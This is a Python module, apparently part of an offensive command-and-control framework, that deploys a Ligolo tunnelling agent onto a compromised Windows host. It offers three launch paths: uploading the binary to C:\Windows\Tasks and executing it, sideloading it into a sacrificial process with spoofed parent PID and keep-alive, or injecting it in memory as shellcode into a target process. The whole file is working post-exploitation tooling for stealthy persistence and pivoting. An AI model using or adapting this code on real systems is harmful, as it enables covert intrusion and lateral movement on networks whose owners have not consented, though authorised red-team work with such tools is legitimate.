"""
Callback operations: Ligolo agent deployment.

Supports execution methods:
- upload-execute: Upload binary to target then execute (for native EXEs like Go binaries)
- sideload: Sideload shared library/EXE into sacrificial process with --keep-alive
- execute-shellcode: Raw shellcode executed in-memory via execute_shellcode
"""

from pathlib import Path

from .base import (
    BaseOperation, upload_overwrite, sideload_with_params,
    resolve_ppid, parse_process_params,
    parse_shellcode_params, resolve_shellcode_pid,
)


async def deploy_ligolo(op_id: str, session_id: str, params: dict):
    """Upload and execute a Ligolo agent on the target.

    Parameters (from action template):
        exec_method: "upload-execute", "sideload", or "execute-shellcode"
        filepath: Path to the Ligolo agent file on the operator machine
        insecure: If truthy, adds --insecure to the agent arguments
        process: Sacrificial process path (for sideload)
        process_args: Arguments for the sacrificial process
        ppid: Parent PID or process name to spoof (for sideload)
    """
    op = BaseOperation(op_id, session_id, action_id=params.get("_action_id"))
    session = await op.get_session()

    exec_method = params.get("exec_method", "upload-execute")
    filepath = params.get("filepath", "").strip()
    insecure = params.get("insecure", "")

    if not filepath:
        op.log("No agent filepath specified", level="error")
        return

    agent_path = Path(filepath)
    if not agent_path.exists():
        op.log(f"Agent file not found: {agent_path}", level="error")
        return

    # Build arguments list
    args_parts = []
    if insecure and insecure not in ("false", "0", "off"):
        args_parts.append("--insecure")

    agent_data = agent_path.read_bytes()
    op.log(f"Loaded agent ({len(agent_data)} bytes) from {agent_path.name}")

    # Parse process spoofing parameters
    proc = parse_process_params(params)

    if exec_method in ("sideload", "execute-shellcode"):
        ppid = await resolve_ppid(session, proc["ppid"])
        proc_args_str = " ".join(proc["process_args"])
        op.log(f"Process config: {proc['process']} {proc_args_str} (PPID: {proc['ppid']} -> {ppid or 'none'})")

    if exec_method == "upload-execute":
        # Upload the native binary to a temp directory on the target, then execute it
        remote_dir = "C:\\Windows\\Tasks"
        remote_path = f"{remote_dir}\\{agent_path.name}"

        op.log_cmd("upload", agent_path.name, dest=remote_path)
        try:
            await upload_overwrite(session, remote_path, agent_data)
            op.log(f"Uploaded {agent_path.name} to {remote_path}")
        except Exception as e:
            op.log(f"Upload failed: {e}", level="error")
            return

        op.log_cmd("execute", remote_path, args_parts)
        try:
            await session.execute(remote_path, args_parts, output=False)
            op.log("Ligolo agent launched via upload-execute (backgrounded)")
        except Exception as e:
            op.log(f"Execution failed: {e}", level="error")

    elif exec_method == "sideload":
        arguments = " ".join(args_parts)
        op.log(f"[*] sideload --keep-alive -p {proc['process']} -- {agent_path.name} {arguments}".rstrip())
        try:
            result = await sideload_with_params(
                session,
                data=agent_data,
                process_name=proc["process"],
                arguments=arguments,
                entry_point="",
                kill=False,  # --keep-alive
                ppid=ppid,
                process_args=proc["process_args"],
            )
            stdout = result.Result if result.Result else ""
            if stdout:
                op.log(f"Sideload output: {stdout[:500]}")
            op.log("Ligolo agent launched via sideload (keep-alive)")
        except Exception as e:
            op.log(f"sideload failed: {e}", level="error")

    elif exec_method == "execute-shellcode":
        sc_cfg = parse_shellcode_params(params)
        shellcode_pid = await resolve_shellcode_pid(session, sc_cfg["shellcode_pid"])
        op.log(f"Shellcode config: target {sc_cfg['shellcode_pid'] or '(self)'} -> PID {shellcode_pid}")
        op.log(f"[*] execute-shellcode -p {shellcode_pid} -- {agent_path.name}")
        try:
            await session.execute_shellcode(
                data=agent_data,
                rwx=False,
                pid=shellcode_pid,
            )
            op.log("Ligolo agent launched via execute-shellcode")
        except Exception as e:
            op.log(f"execute-shellcode failed: {e}", level="error")

    else:
        op.log(f"Unknown execution method: {exec_method}", level="error")
